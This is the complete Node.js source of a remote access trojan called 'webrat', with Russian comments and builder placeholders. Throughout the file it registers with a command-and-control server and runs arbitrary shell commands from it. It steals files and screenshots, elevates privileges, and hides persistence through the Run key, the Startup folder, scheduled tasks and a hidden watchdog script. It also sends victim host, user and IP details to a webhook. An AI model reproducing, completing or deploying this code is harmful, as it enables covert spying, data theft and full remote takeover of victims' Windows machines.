'use strict';
// webrat agent — запуск: node agent.js
const os = require('node:os');
const fs = require('node:fs');
const path = require('node:path');
const { exec, execSync, spawn } = require('node:child_process');

const C2 = '__C2__'.replace(/\/+$/, '');
const KEY = '__KEY__';
const TAG = '__TAG__';
const BUILD = '__BUILD__';
const FEATURES = __FEATURES__;
const ADMIN = __ADMIN__;
const STARTUP = __STARTUP__;
const RUNKEY = __RUN__;
const WEBHOOK = '__WEBHOOK__';
const CONN = __CONN__;
const NEWCONN = __NEWCONN__;
const SHOT = __SHOT__;
const SYS = __SYS__;
const COPY = __COPYON__;
const COPYDIR = '__COPYDIR__';
const COPYNAME = '__COPYNAME__';
const SCHTASK = __SCHTASK__;
const TASKNAME = '__TASKNAME__';
const WD = __WD__;
const WDNAME = '__WDNAME__';
const POLL = 1500;
const MAX = 8 * 1024 * 1024;

let ID = null;

function post(p, body) {
  return fetch(C2 + p, {
    method: 'POST',
    headers: { 'content-type': 'application/json', 'x-key': KEY },
    body: JSON.stringify(body)
  }).then((r) => r.json()).catch(() => null);
}

function run(cmd) {
  return new Promise((resolve) => {
    exec(cmd, { timeout: 30000, maxBuffer: 4 * 1024 * 1024, windowsHide: true }, (err, out, errOut) => {
      resolve(((out || '') + (errOut || '') + (err ? `\n[exit ${err.code}]` : '')).trim() || '(пусто)');
    });
  });
}

function ls(dir) {
  const items = [];
  for (const name of fs.readdirSync(dir)) {
    try {
      const st = fs.statSync(path.join(dir, name));
      items.push({ name, dir: st.isDirectory(), size: st.size, mtime: st.mtimeMs });
    } catch {}
  }
  items.sort((a, b) => Number(b.dir) - Number(a.dir) || a.name.localeCompare(b.name));
  return items;
}

function psShot(out, w, h) {
  const stamp = Date.now();
  const png = path.join(os.tmpdir(), `wr_${stamp}.png`);
  const ps1 = path.join(os.tmpdir(), `wr_${stamp}.ps1`);
  const lines = [
    'Add-Type -AssemblyName System.Windows.Forms,System.Drawing',
    '$s=[Windows.Forms.SystemInformation]::VirtualScreen',
    '$b=New-Object Drawing.Bitmap $s.Width,$s.Height',
    '$g=[Drawing.Graphics]::FromImage($b)',
    '$g.CopyFromScreen($s.Location,[Drawing.Point]::Empty,$b.Size)'
  ];
  if (w) {
    lines.push(`$b2=New-Object Drawing.Bitmap ${w},${h}`);
    lines.push('$g2=[Drawing.Graphics]::FromImage($b2)');
    lines.push(`$g2.DrawImage($b,0,0,${w},${h})`);
    lines.push(`$b2.Save("${png}",[Drawing.Imaging.ImageFormat]::Jpeg)`);
  } else {
    lines.push(`$b.Save("${png}")`);
  }
  fs.writeFileSync(ps1, lines.join('\n'));
  return run(`powershell -NoProfile -ExecutionPolicy Bypass -File "${ps1}"`).then(() => {
    try {
      const data = fs.readFileSync(png).toString('base64');
      fs.unlinkSync(png); fs.unlinkSync(ps1);
      return data;
    } catch { return ''; }
  });
}

const shot = () => psShot(false);
const thumb = () => psShot(true, 320, 180);

async function pushThumb() {
  if (!ID) return;
  const b64 = await thumb();
  if (!b64) return;
  await fetch(`${C2}/api/agent/thumb`, {
    method: 'POST',
    headers: { 'x-key': KEY, 'x-id': ID, 'content-type': 'application/octet-stream' },
    body: Buffer.from(b64, 'base64')
  }).catch(() => {});
}

// ---- права администратора ----

function isAdmin() {
  try { execSync('fltmc', { stdio: 'ignore', windowsHide: true }); return true; }
  catch { return false; }
}

function msgBox(text) {
  const t = text.replace(/'/g, "''");
  exec(`powershell -NoProfile -WindowStyle Hidden -Command "Add-Type -AssemblyName System.Windows.Forms; [System.Windows.Forms.MessageBox]::Show('${t}','webrat','OK','Error')"`);
}

function elevate() {
  const self = process.argv[1];
  if (!self) return false;
  try {
    execSync(`powershell -NoProfile -Command "Start-Process -FilePath 'node' -ArgumentList '\\"${self}\\"','-elev' -Verb RunAs"`, { stdio: 'ignore', windowsHide: true });
    return true;
  } catch { return false; }
}

// ---- пути ----

function expand(s) {
  return String(s).replace(/%([^%]+)%/g, (m, k) => {
    const v = process.env[k] || process.env[k.toUpperCase()];
    return v ? v : m;
  });
}

function baseDir() {
  return process.env.LOCALAPPDATA || process.env.APPDATA || process.env.USERPROFILE || os.tmpdir();
}

function absDir(dir) {
  dir = String(dir || '').trim();
  if (!dir) return '';
  if (!path.isAbsolute(dir)) dir = path.join(baseDir(), dir);
  return path.normalize(dir);
}

function destPath() {
  let dir = absDir(expand(COPYDIR || '%APPDATA%'));
  if (!dir || dir.includes('%')) dir = path.join(baseDir(), 'webrat');
  let name = String(COPYNAME || 'webrat.exe').trim().replace(/[\\/:*?"<>|]+/g, '_');
  if (!/\.js$/i.test(name)) name = name.replace(/\.exe$/i, '') + '.js';
  return path.join(dir, name);
}

function targetPath() {
  if (COPY) return destPath();
  return path.join(baseDir(), 'webrat', 'webrat.js');
}

function selfCopy() {
  if (!COPY) return false;
  try {
    const self = process.argv[1];
    const dst = destPath();
    if (!self || path.resolve(self) === path.resolve(dst)) return false;
    fs.mkdirSync(path.dirname(dst), { recursive: true });
    fs.copyFileSync(self, dst);
    if (!fs.existsSync(dst) || fs.statSync(dst).size === 0) return false;
    const p = spawn(process.execPath, [dst], { detached: true, stdio: 'ignore', windowsHide: true });
    p.unref();
    return true;
  } catch { return false; }
}

// ---- задачи, автозапуск, удаление ----

function wscriptPath() {
  return path.join(process.env.SystemRoot || 'C:\\Windows', 'System32', 'wscript.exe');
}

function addTask(name, target, everyMinute) {
  try {
    const tr = /\.vbs$/i.test(target) ? `"${wscriptPath()}" //B "${target}"` : `"${target}"`;
    let args = `schtasks /create /tn "${name}" /tr ${tr} /f`;
    args += everyMinute ? ' /sc minute /mo 1' : ' /sc onlogon';
    if (ADMIN) args += ' /rl highest';
    execSync(args, { windowsHide: true, stdio: 'ignore' });
    return true;
  } catch { return false; }
}

function wdScript(target) {
  const dir = path.dirname(target);
  const p = path.join(dir, 'wdt.vbs');
  const exe = path.basename(target);
  const lines = [
    "' webrat watchdog",
    'On Error Resume Next',
    'Dim fso, sh, d, exe, bak, alive, p, runner',
    'Set fso = CreateObject("Scripting.FileSystemObject")',
    'Set sh = CreateObject("WScript.Shell")',
    'd = fso.GetParentFolderName(WScript.ScriptFullName)',
    `exe = d & "\\${exe}"`,
    'bak = d & "\\wdt.dat"',
    'If Not fso.FileExists(exe) Then',
    '  If fso.FileExists(bak) Then fso.CopyFile bak, exe, True',
    'End If',
    'If Not fso.FileExists(exe) Then WScript.Quit',
    'alive = False',
    `For Each p In GetObject("winmgmts:\\.\\root\\cimv2").ExecQuery("Select CommandLine From Win32_Process Where Name='node.exe'")`,
    '  If InStr(1, p.CommandLine & "", exe, vbTextCompare) > 0 Then alive = True',
    'Next',
    `runner = "${process.execPath}"`,
    'If Not alive Then sh.Run """" & runner & """ """ & exe & """", 0, False',
    ''
  ];
  fs.writeFileSync(p, lines.join('\r\n'));
  return p;
}

function startupFile() {
  return path.join(process.env.APPDATA || '', 'Microsoft', 'Windows', 'Start Menu', 'Programs', 'Startup', 'webrat.bat');
}

function wdStartupPath() {
  return path.join(process.env.APPDATA || '', 'Microsoft', 'Windows', 'Start Menu', 'Programs', 'Startup', 'webrat_wd.cmd');
}

function install() {
  let target = targetPath();
  const self = process.argv[1];
  try {
    if (self && path.resolve(self) !== path.resolve(target)) {
      fs.mkdirSync(path.dirname(target), { recursive: true });
      fs.copyFileSync(self, target);
      if (!fs.existsSync(target) || fs.statSync(target).size === 0) target = self;
    }
  } catch { if (self) target = self; }

  if (STARTUP) {
    try {
      fs.writeFileSync(startupFile(), `@echo off\r\nstart "" /min "${process.execPath}" "${target}"\r\n`);
    } catch {}
  }
  if (RUNKEY) {
    try {
      const vbs = path.join(path.dirname(target), 'wr.vbs');
      fs.writeFileSync(vbs, `CreateObject("WScript.Shell").Run """${process.execPath}"" ""${target}""", 0, False\r\n`);
      execSync(`reg add "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run" /v webrat /t REG_SZ /d "\\"${wscriptPath()}\\" //B \\"${vbs}\\"" /f`, { windowsHide: true });
    } catch {}
  }
  if (SCHTASK) addTask(TASKNAME || 'webrat', target, false);

  if (WD) {
    try {
      const bak = path.join(path.dirname(target), 'wdt.dat');
      fs.copyFileSync(target, bak);
      execSync(`attrib +h "${bak}"`, { windowsHide: true, stdio: 'ignore' });
    } catch {}
    const vbs = wdScript(target);
    if (!addTask(WDNAME || 'webrat_wd', vbs, true)) {
      try {
        fs.writeFileSync(wdStartupPath(), `@echo off\r\nstart "" /min "${wscriptPath()}" //B "${vbs}"\r\n`);
      } catch {}
    }
  }
}

function uninstall() {
  try {
    execSync('reg delete "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run" /v webrat /f', { windowsHide: true, stdio: 'ignore' });
  } catch {}
  try { fs.unlinkSync(startupFile()); } catch {}
  try { fs.unlinkSync(wdStartupPath()); } catch {}
  try { execSync(`schtasks /delete /tn "${TASKNAME || 'webrat'}" /f`, { windowsHide: true, stdio: 'ignore' }); } catch {}
  try { execSync(`schtasks /delete /tn "${WDNAME || 'webrat_wd'}" /f`, { windowsHide: true, stdio: 'ignore' }); } catch {}

  try {
    const self = process.argv[1];
    if (!self) return;
    const dir = path.dirname(self);
    const script = path.join(os.tmpdir(), `wr_un_${Date.now()}.cmd`);
    fs.writeFileSync(script, [
      '@echo off',
      'timeout /t 2 /nobreak >nul',
      `del /f /q "${self}" 2>nul`,
      `del /f /q "${path.join(dir, 'wdt.vbs')}" 2>nul`,
      `del /f /q "${path.join(dir, 'wdt.dat')}" 2>nul`,
      `del /f /q "${path.join(dir, 'wr.vbs')}" 2>nul`,
      `rd /q "${dir}" 2>nul`,
      'del /f /q "%~f0" 2>nul'
    ].join('\r\n'));
    spawn('cmd', ['/c', script], { detached: true, stdio: 'ignore', windowsHide: true }).unref();
    setTimeout(() => process.exit(0), 700);
  } catch {}
}

// ---- webhook ----

function isFirstRun() {
  const p = path.join(process.env.APPDATA || os.homedir(), 'webrat', 'seen');
  if (fs.existsSync(p)) return false;
  fs.mkdirSync(path.dirname(p), { recursive: true });
  fs.writeFileSync(p, '1');
  return true;
}

function hookFields(ip) {
  return [
    { name: 'host', value: os.hostname(), inline: true },
    { name: 'user', value: os.userInfo().username, inline: true },
    { name: 'ip', value: ip || '—', inline: true },
    { name: 'os', value: `${os.type()} ${os.release()} ${os.arch()}`, inline: true },
    { name: 'tag', value: TAG, inline: true },
    { name: 'build', value: BUILD, inline: true }
  ];
}

async function hook(kind, ip) {
  if (!WEBHOOK) return;
  const isNew = kind === 'new';
  await fetch(WEBHOOK, {
    method: 'POST',
    headers: { 'content-type': 'application/json' },
    body: JSON.stringify({
      username: 'webrat',
      embeds: [{
        title: isNew ? 'new connect' : 'connect',
        color: isNew ? 0x4da3ff : 0x2ecc71,
        fields: hookFields(ip),
        footer: { text: 'webrat panel' },
        timestamp: new Date().toISOString()
      }]
    })
  }).catch(() => {});
}

async function hookShot(ip) {
  if (!WEBHOOK) return;
  const b64 = await shot();
  if (!b64) return;
  const form = new FormData();
  form.append('payload_json', JSON.stringify({
    username: 'webrat',
    embeds: [{
      title: 'screenshot',
      color: 0x9b59b6,
      image: { url: 'attachment://screen.jpg' },
      fields: hookFields(ip),
      footer: { text: 'webrat panel' },
      timestamp: new Date().toISOString()
    }]
  }));
  form.append('files[0]', new Blob([Buffer.from(b64, 'base64')], { type: 'image/jpeg' }), 'screen.jpg');
  await fetch(WEBHOOK, { method: 'POST', body: form }).catch(() => {});
}

function sysFields(ip) {
  const gb = (n) => (n / 1073741824).toFixed(1) + ' гб';
  const up = os.uptime();
  const upStr = `${Math.floor(up / 86400)}д ${Math.floor((up % 86400) / 3600)}ч ${Math.floor((up % 3600) / 60)}м`;
  let osName = 'windows';
  try {
    const out = execSync('reg query "HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion" /v ProductName', { windowsHide: true }).toString();
    const m = out.match(/REG_SZ\s+(.+)/);
    osName = m ? m[1].trim() : 'windows';
  } catch {}
  return [
    { name: 'host', value: os.hostname(), inline: true },
    { name: 'user', value: os.userInfo().username, inline: true },
    { name: 'ip', value: ip || '—', inline: true },
    { name: 'os', value: `${osName} ${os.release()}`, inline: false },
    { name: 'cpu', value: (os.cpus()[0] || {}).model || '—', inline: false },
    { name: 'ram', value: `${gb(os.totalmem() - os.freemem())} / ${gb(os.totalmem())}`, inline: true },
    { name: 'uptime', value: upStr, inline: true }
  ];
}

async function hookSys(ip) {
  if (!WEBHOOK) return;
  await fetch(WEBHOOK, {
    method: 'POST',
    headers: { 'content-type': 'application/json' },
    body: JSON.stringify({
      username: 'webrat',
      embeds: [{
        title: 'system info',
        color: 0xf1c40f,
        fields: sysFields(ip),
        footer: { text: 'webrat panel' },
        timestamp: new Date().toISOString()
      }]
    })
  }).catch(() => {});
}

async function announce(ip) {
  if (!WEBHOOK) return;
  if (NEWCONN && isFirstRun()) {
    await hook('new', ip);
    await new Promise((r) => setTimeout(r, 900));
  }
  if (CONN) {
    await hook('connect', ip);
    await new Promise((r) => setTimeout(r, 900));
  }
  if (SHOT) {
    await hookShot(ip);
    await new Promise((r) => setTimeout(r, 900));
  }
  if (SYS) await hookSys(ip);
}

function persist() {
  if (!FEATURES.includes('persistence')) return;
  try {
    const self = process.argv[1];
    if (!self) return;
    const dir = path.join(process.env.APPDATA || os.homedir(), 'webrat');
    fs.mkdirSync(dir, { recursive: true });
    const copy = path.join(dir, 'agent.js');
    if (path.resolve(self) !== path.resolve(copy)) fs.copyFileSync(self, copy);
    if (FEATURES.includes('autostart')) {
      const startup = path.join(process.env.APPDATA || '', 'Microsoft', 'Windows', 'Start Menu', 'Programs', 'Startup');
      fs.writeFileSync(path.join(startup, 'webrat.bat'), `@echo off\r\nstart "" /min "${process.execPath}" "${copy}"\r\n`);
    }
  } catch {}
}

async function zipDir(dir) {
  const out = path.join(os.tmpdir(), `wr_${Date.now()}.zip`);
  await run(`powershell -NoProfile -Command "Compress-Archive -LiteralPath '${dir.replace(/'/g, "''")}' -DestinationPath '${out}' -Force"`);
  return fs.existsSync(out) ? out : '';
}

async function main() {
  const elevated = process.argv.slice(2).includes('-elev');

  if (ADMIN && !isAdmin()) {
    if (!elevated && elevate()) { setTimeout(() => process.exit(0), 400); return; }
    msgBox('клиент запущен без прав администратора.\n\nЗапустите файл с правами администратора.');
    return;
  }

  if (selfCopy()) { setTimeout(() => process.exit(0), 300); return; }

  install();
  persist();

  const reg = await post('/api/agent/register', {
    host: os.hostname(),
    os: `${os.type()} ${os.release()} ${os.arch()}`,
    user: os.userInfo().username,
    tag: TAG,
    build: BUILD
  });
  if (!reg || !reg.id) { setTimeout(main, 5000); return; }
  ID = reg.id;
  announce(reg.ip);
  pushThumb();
  setInterval(pushThumb, 45000);

  for (;;) {
    const r = await post('/api/agent/poll', { id: ID, tag: TAG });
    if (!r || r.error === 'unknown') { ID = null; setTimeout(main, 3000); return; }

    for (const c of r.commands || []) {
      let data = '', ok = true;
      try {
        if (c.type === 'shell') data = await run(c.arg);
        else if (c.type === 'ls') data = JSON.stringify(ls(c.arg || os.homedir()));
        else if (c.type === 'zip') {
          const z = await zipDir(c.arg);
          if (!z) throw new Error('не удалось упаковать');
          data = JSON.stringify({ path: z, size: fs.statSync(z).size });
        } else if (c.type === 'dl') {
          const buf = fs.readFileSync(c.arg);
          data = buf.length > MAX ? '__too_big__' : buf.toString('base64');
        } else if (c.type === 'up') {
          const buf = Buffer.from(c.data || '', 'base64');
          fs.mkdirSync(path.dirname(c.arg), { recursive: true });
          fs.writeFileSync(c.arg, buf);
          data = `записано ${buf.length} б`;
        } else if (c.type === 'shot') data = await shot();
        else if (c.type === 'uninstall') { uninstall(); data = 'удалено'; }
        else data = 'неизвестная команда';
      } catch (e) { ok = false; data = String(e.message || e); }
      await post('/api/agent/result', { id: ID, cid: c.cid, ok, data });
    }

    await new Promise((r) => setTimeout(r, POLL));
  }
}

main();
